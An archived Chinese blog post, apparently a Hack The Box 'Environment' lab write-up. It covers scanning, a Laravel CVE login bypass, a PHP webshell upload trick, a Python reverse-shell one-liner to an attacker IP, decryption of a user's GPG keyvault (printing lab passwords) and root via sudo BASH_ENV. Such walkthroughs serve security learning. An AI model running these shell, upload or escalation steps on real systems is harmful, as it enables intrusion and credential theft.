---
title: HTB Environment
author: zsm
blog_name: Zsm's blog
blog_url: https://www.zhuangsanmeng.xyz/
source_url: https://www.zhuangsanmeng.xyz/posts/htb-environment
published_at: '2025-06-02'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- zsm
- CTF
- Crypto
- 密码学
- Web安全
- 渗透测试
- writeup
- 开发笔记
- HTB
summary: HTB Environment，渗透，wp
license: 版权归原作者所有
content_hash: sha256:4448dc35f44cecba53e74feee54c23d20f0aba165cc612cf804841904223bbb6
---

> **原文标题**：HTB Environment
> **作者 / 博客**：zsm（[Zsm's blog](https://www.zhuangsanmeng.xyz/)）
> **原文链接**：<https://www.zhuangsanmeng.xyz/posts/htb-environment>
> **发布日期**：2025-06-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

HTB Environment

2025-06-02

[渗透](/archive/?category=%E6%B8%97%E9%80%8F)

/

 [HTB](/archive/?tag=HTB)

857 字

4 分钟

## 前言

一个很有意思的靶机，HTB中等难度

## 外网打点

按照惯例nmap+dirsearch

```
nmap -sC -sV 10.10.11.67Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-31 20:35 CSTStats: 0:01:21 elapsed; 0 hosts completed (1 up), 1 undergoing Connect ScanConnect Scan Timing: About 46.63% done; ETC: 20:38 (0:01:29 remaining)Stats: 0:02:17 elapsed; 0 hosts completed (1 up), 1 undergoing Connect ScanConnect Scan Timing: About 54.81% done; ETC: 20:39 (0:01:50 remaining)Stats: 0:03:05 elapsed; 0 hosts completed (1 up), 1 undergoing Connect ScanConnect Scan Timing: About 61.43% done; ETC: 20:40 (0:01:54 remaining)Stats: 0:05:10 elapsed; 0 hosts completed (1 up), 1 undergoing Connect ScanConnect Scan Timing: About 79.51% done; ETC: 20:42 (0:01:19 remaining)Stats: 0:06:55 elapsed; 0 hosts completed (1 up), 1 undergoing Connect ScanConnect Scan Timing: About 94.33% done; ETC: 20:43 (0:00:25 remaining)Stats: 0:06:55 elapsed; 0 hosts completed (1 up), 1 undergoing Connect ScanConnect Scan Timing: About 94.34% done; ETC: 20:43 (0:00:25 remaining)Nmap scan report for 10.10.11.67Host is up (1.1s latency).Not shown: 998 closed tcp ports (conn-refused)PORT   STATE SERVICE VERSION22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u5 (protocol 2.0)| ssh-hostkey:|   256 5c:02:33:95:ef:44:e2:80:cd:3a:96:02:23:f1:92:64 (ECDSA)|_  256 1f:3d:c2:19:55:28:a1:77:59:51:48:10:c4:4b:74:ab (ED25519)80/tcp open  http    nginx 1.22.1|_http-title: Did not follow redirect to http://environment.htb|_http-server-header: nginx/1.22.1Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
 python dirsearch.py -u http://environment.htb -w /Users/zsm/CTF/tool/kali_word/dirb/wordlists/big.txt  _|. _ _  _  _  _ _|_    v0.4.3 (_||| _) (/_(_|| (_| )
Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 20469
Target: http://environment.htb/
[20:45:45] Scanning:[20:49:52] 301 -   169B - /build  ->  http://environment.htb/build/[20:49:52] 301 -   169B - /build  ->  http://environment.htb/build/[20:52:23] 200 -     0B - /favicon.ico[20:55:04] 200 -    2KB - /login[20:55:04] 302 -   358B - /logout  ->  http://environment.htb/login[20:55:10] 405 -  244KB - /mailing[20:58:33] 200 -    24B - /robots.txt[21:00:09] 301 -   169B - /storage  ->  http://environment.htb/storage/[21:01:19] 200 -    2KB - /up[21:01:20] 405 -  244KB - /upload[21:01:39] 301 -   169B - /vendor  ->  http://environment.htb/vendor/
Task Completed
```

有个很明显的登录页面，进去看看，随便输入试试

![image.png](./images/01.webp)

有报错回显，但是目前不知道有什么可以打的地方

`mailing`这个也可以访问，并且看见`PHP 8.2.28 — Laravel 11.30.0`，在登录去打[CVE-2024-52301](https://github.com/Nyamort/CVE-2024-52301)，并且这个页面好像可以泄漏部分源码的，但是我没怎么看，直接按照cve的打了

成功登录之后发现有图片上传的地方，传个马上去，注意`*.php`的话访问只会下载，所以要`*.php.`

```
------WebKitFormBoundaryILrUEQYf3y8xqp85Content-Disposition: form-data; name="upload"; filename="zsm.php."Content-Type: image/png
```

成功拿到路径

```
{"url":"http:\/\/environment.htb\/storage\/files\/zsm.php","uploaded":"http:\/\/environment.htb\/storage\/files\/zsm.php"}
```

这个马是可以用的，但是不知道为什么`bash`弹一直出不来，我就直接用python弹了

> python3 -c ‘import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((“10.10.16.39”,4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(“/bin/bash”)’

可以拿到user.txt

```
Connection from 10.10.11.67:44294www-data@environment:~/app/storage/app/public/files$ lslsbethany.png  hish.png  jono.pngwww-data@environment:~/app/storage/app/public/files$ cd ~cd ~www-data@environment:~$ lslsapp  htmlwww-data@environment:~$ cd /homecd /homewww-data@environment:/home$ lslshishwww-data@environment:/home$ cd hishcd hishwww-data@environment:/home/hish$ lslsbackup  root.sh  user.txt
```

## 提权

先提权到用户`hish`，在`backup`里面发现好东西

```
www-data@environment:/home/hish/backup$ lslskeyvault.gpg
```

有个gpg文件，找了个通用的方法

```
# 1. 拷贝 hish 用户的密钥目录cp -r /home/hish/.gnupg /tmp/mygnupg
# 2. 设置权限chmod -R 700 /tmp/mygnupg
# 3. 确认是否存在私钥gpg --homedir /tmp/mygnupg --list-secret-keys
# 4. 解密 keyvault.gpggpg --homedir /tmp/mygnupg --output /tmp/message.txt --decrypt /home/hish/backup/keyvault.gpg
www-data@environment:~$ ls /tmpls /tmpmessage.txtmygnupgsystemd-private-71ad283a49be45459b5ebdeb26ff8e08-systemd-logind.service-dwJgyfsystemd-private-71ad283a49be45459b5ebdeb26ff8e08-systemd-timesyncd.service-LkFYouvmware-root_499-2117352874www-data@environment:~$ cat /tmp/message.txtcat /tmp/message.txtPAYPAL.COM -> Ihaves0meMon$yhere123ENVIRONMENT.HTB -> marineSPm@ster!!FACEBOOK.COM -> summerSunnyB3ACH!!www-data@environment:~$ su hishsu hishPassword: marineSPm@ster!!
```

这个时候就是用户权限了，先正常信息收集

```
hish@environment:/var/www$ sudo -lsudo -l[sudo] password for hish: marineSPm@ster!!
Matching Defaults entries for hish on environment:    env_reset, mail_badpass,    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,    env_keep+="ENV BASH_ENV", use_pty
User hish may run the following commands on environment:    (ALL) /usr/bin/systeminfo
```

其中可以看到`env_keep`保留了`ENV`和`BASH_ENV`两个环境变量因此可以用于绕过

```
hish@environment:~$ echo 'bash -p' > exp.shecho 'bash -p' > exp.shhish@environment:~$ chmod +x exp.shchmod +x exp.shhish@environment:~$ sudo BASH_ENV=./exp.sh /usr/bin/systeminfosudo BASH_ENV=./exp.sh /usr/bin/systeminforoot@environment:/home/hish# ididuid=0(root) gid=0(root) groups=0(root)root@environment:/home/hish# cat /root/*cat /root/*1ec8b9b660747555f3ee577fc32f3250cat: /root/scripts: Is a directory
```

## 总结

知道cve很关键，感觉有必要屯一点cve的poc了，pgp文件很关键，要知道怎么做，最后就是环境变量的提权

HTB Environment

<https://www.zhuangsanmeng.xyz/posts/htb-environment/>

作者

zsm

发布于

2025-06-02

许可协议

MIT

部分信息可能已经过时

[关于MVC的小笔记or总结](/posts/thinking-mvc/) [THM WhyHackMe](/posts/thm-whyhackme/)

[豫ICP备2024048128号-1](https://beian.miit.gov.cn/)

NORMAL | © 2026 zsm |     main

utf-8 | astro  | [RSS](/rss/) [Atom](/atom/) [Sitemap](/sitemap-index.xml)
